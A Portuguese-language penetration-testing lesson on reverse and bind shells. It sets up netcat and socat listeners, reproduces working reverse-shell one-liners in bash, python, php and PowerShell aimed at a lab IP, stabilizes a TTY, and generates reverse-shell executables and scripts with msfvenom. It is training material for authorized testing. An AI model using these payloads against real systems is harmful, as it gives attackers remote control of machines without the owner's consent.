## Introdução

Quando você explora uma falha em um alvo autorizado e consegue executar um comando, o próximo passo quase sempre é conseguir uma sessão interativa, um shell que aceite seus comandos como se você estivesse sentado na frente daquela máquina. Existem duas formas de obter esse acesso pela rede, o shell reverso e o bind shell, e entender a diferença entre eles é o que decide se você vai conseguir atravessar um firewall ou bater numa parede. Esta aula trata de laboratório e de testes autorizados, você só deve rodar esses comandos contra sistemas que tem permissão explícita por escrito para testar, pratique em máquinas próprias ou em ambientes de treino que você mesmo monte.

Nesta aula você vai entender quem conecta em quem nos dois modelos, montar um listener com netcat e com socat, reconhecer os payloads de shell mais usados, estabilizar um shell cru para ter uma sessão utilizável de verdade, e gerar payloads com o msfvenom.

Objetivos de aprendizado:

- Distinguir shell reverso de bind shell e saber qual usar em cada cenário de rede
- Montar um listener para receber conexões com netcat e com socat
- Reconhecer payloads reais de shell reverso em bash, python, php e powershell
- Estabilizar um shell cru em um TTY completo com job control e histórico
- Gerar payloads de shell com o msfvenom em formatos diferentes

## Reverse shell vs bind shell

A diferença entre os dois está em quem inicia a conexão TCP, e isso muda tudo quando existe um firewall no caminho.

No **bind shell** a máquina alvo abre uma porta e fica escutando, esperando que você conecte nela. O alvo é o servidor da conexão, você é o cliente. O problema prático é que firewalls de borda quase sempre bloqueiam conexões de entrada vindas de fora para portas arbitrárias do alvo, então o bind shell costuma só funcionar quando você já está na mesma rede interna, ou quando a porta escolhida por acaso está liberada para entrada.

No **shell reverso** a lógica se inverte, a máquina alvo conecta de volta para você. Você monta um listener na sua máquina de ataque e fica esperando, o alvo inicia a conexão de saída até você. Isso funciona muito melhor na prática porque a maioria das redes permite tráfego de saída com folga, principalmente em portas comuns como 443 ou 53, e porque o NAT e o firewall tendem a liberar conexões que partem de dentro. Por isso o shell reverso é a escolha padrão na maioria dos testes.

| Aspecto | Bind shell | Shell reverso |
| --- | --- | --- |
| Quem escuta | O alvo | Você (atacante) |
| Quem conecta | Você (atacante) | O alvo |
| Sentido no firewall | Entrada no alvo | Saída do alvo |
| Quando usar | Mesma rede, porta liberada | Alvo atrás de NAT/firewall |
| Fragilidade | Entrada costuma ser bloqueada | Depende de saída liberada |

A regra prática fica assim, se o alvo está atrás de NAT ou de um firewall que bloqueia entrada, use shell reverso, se você está na mesma rede e a entrada está livre, o bind shell também serve.

## O listener com netcat e socat

Nos dois casos você precisa de um lado escutando. Para o shell reverso, quem escuta é você, e a ferramenta clássica é o netcat. O comando para abrir um listener na porta 4444 é direto:

```bash
nc -lvnp 4444
```

As flags significam `-l` para modo listen, `-v` para verbose e ver quando a conexão chegar, `-n` para não resolver DNS e ser mais rápido, e `-p 4444` para a porta. Quando o alvo conectar de volta, você recebe o shell naquela janela.

O netcat tem limitações, ele não cifra nada e entrega um shell cru sem TTY. O socat resolve as duas coisas. Um listener socat simples equivalente ao netcat fica assim:

```bash
socat -d -d TCP-LISTEN:4444,reuseaddr STDOUT
```

A grande vantagem do socat é que ele consegue negociar um TTY completo direto do payload, evitando boa parte do trabalho de estabilização, e consegue cifrar o canal com TLS usando os endereços `OPENSSL-LISTEN` e `OPENSSL`. Para receber um shell com TTY já funcional via socat, o listener fica:

```bash
socat -d -d FILE:`tty`,raw,echo=0 TCP-LISTEN:4444
```

Para um bind shell, quem escuta é o alvo, então o listener roda lá e você conecta com `nc -nv IP_DO_ALVO 4444`.

## Payloads reais de shell reverso

Depois do listener de pé, o alvo precisa executar um comando que conecte de volta para você. Substitua `10.10.14.5` pelo seu IP e `4444` pela sua porta em todos os exemplos. Estes payloads vêm da Reverse Shell Cheatsheet do projeto PayloadsAllTheThings.

Bash usando o recurso `/dev/tcp`, que abre um socket sem precisar de netcat instalado:

```bash
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1
```

Python, útil quando o alvo tem interpretador mas não tem bash com `/dev/tcp`:

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

PHP, comum quando você tem execução de código em uma aplicação web:

```bash
php -r '$sock=fsockopen("10.10.14.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

PowerShell, para alvos Windows, em uma linha:

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.5',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

A escolha do payload depende do que existe no alvo, se bash está presente comece pelo `/dev/tcp` por ser o mais limpo, se não houver tente python, e em aplicações web o PHP costuma ser o caminho.

## Estabilização de TTY passo a passo

Um shell cru vindo do netcat é frustrante, você não tem autocomplete, setas não funcionam, `Ctrl+C` mata a sua sessão inteira em vez de interromper o comando, e editores como `vi` ou `sudo` reclamam que não há terminal. A estabilização transforma esse shell cru em um terminal interativo de verdade. O procedimento clássico, quando há python no alvo, é este:

```bash
# 1. no shell cru recebido, crie um pseudoterminal
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. envie o shell para segundo plano
#    pressione Ctrl+Z

# 3. na sua maquina, ajuste o terminal local para modo raw
stty raw -echo; fg

# 4. de volta no shell do alvo, exporte o tipo e tamanho do terminal
export TERM=xterm
```

O passo 1 troca o shell cru por um bash rodando sob um pseudoterminal criado pelo módulo `pty` do python. O `Ctrl+Z` suspende a sessão e devolve você ao seu terminal local. O `stty raw -echo` desliga o processamento de linha e o eco do seu terminal, passando as teclas direto para o alvo, e o `fg` traz o shell de volta ao primeiro plano. Por fim `export TERM=xterm` ensina ao shell o tipo de terminal, o que faz programas de tela funcionarem. Depois disso você tem setas, histórico, `Ctrl+C` comportado e job control. Se usar socat com o payload de TTY, nada disso é necessário, o terminal já vem pronto.

## Geração de payloads com msfvenom

O msfvenom é o gerador de payloads do Metasploit Framework, ele monta o código de shell reverso em dezenas de formatos e arquiteturas. A estrutura do comando é sempre payload, opções e formato. Para um executável de shell reverso Windows:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o shell.exe
```

Para um binário ELF em Linux:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell.elf
```

Para um script PHP que você sobe em uma aplicação web vulnerável:

```bash
msfvenom -p php/reverse_php LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.php
```

Aqui `-p` é o payload, `LHOST` e `LPORT` são o seu IP e porta de escuta, `-f` é o formato de saída e `-o` o arquivo. Liste os payloads disponíveis com `msfvenom --list payloads` e os formatos com `msfvenom --list formats`. Payloads que terminam em `shell_reverse_tcp` entregam um shell comum no seu listener netcat, já os que começam com `meterpreter` precisam do handler do Metasploit para receber a sessão.

## Dicas e erros comuns

- Prefira portas de saída comuns como 443 ou 53 para o shell reverso, elas quase sempre passam pelo firewall sem bloqueio
- Sempre suba o listener antes de disparar o payload, se o alvo conectar e não houver quem escute a conexão morre
- Erro comum, esquecer de trocar o IP de exemplo pelo seu, o shell tenta conectar num endereço que não é o seu e nada chega
- Erro comum, rodar `stty raw -echo` e esquecer o `fg`, o terminal fica mudo, se travar digite `reset` e tecle Enter para recuperar
- Se o bash `/dev/tcp` não funcionar, o alvo pode ter um shell que não é bash, invoque `bash -c` explicitamente ou troque para python
- Ao usar msfvenom com `meterpreter`, lembre que netcat não recebe meterpreter, você precisa do `multi/handler` do Metasploit

## Resumo

Você viu que no bind shell o alvo escuta e você conecta, enquanto no shell reverso você escuta e o alvo conecta de volta, e que o reverso é o padrão porque atravessa NAT e firewalls que liberam saída. Montou listeners com netcat e com socat, reconheceu payloads reais em bash, python, php e powershell, estabilizou um shell cru em um TTY completo com `pty`, `stty raw -echo` e `fg`, e gerou executáveis e scripts com o msfvenom em formatos diferentes.

### Mini-tarefa

Em uma máquina de laboratório própria, com dois hosts na mesma rede ou duas VMs que você controla, faça o seguinte:

1. Abra um listener com `nc -lvnp 4444` na máquina de ataque
2. No segundo host, dispare o payload bash `/dev/tcp` apontando para o IP da máquina de ataque
3. Confirme que recebeu o shell e teste que as setas e o `Ctrl+C` não funcionam direito
4. Estabilize a sessão com o procedimento `pty` mais `stty raw -echo; fg` e verifique que agora tem histórico e job control

## Referências

- [PayloadsAllTheThings - Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [netcat (nc) manual page](https://man.openbsd.org/nc.1)
- [socat manual page](http://www.dest-unreach.org/socat/doc/socat.html)
- [msfvenom - Offensive Security / Metasploit documentation](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
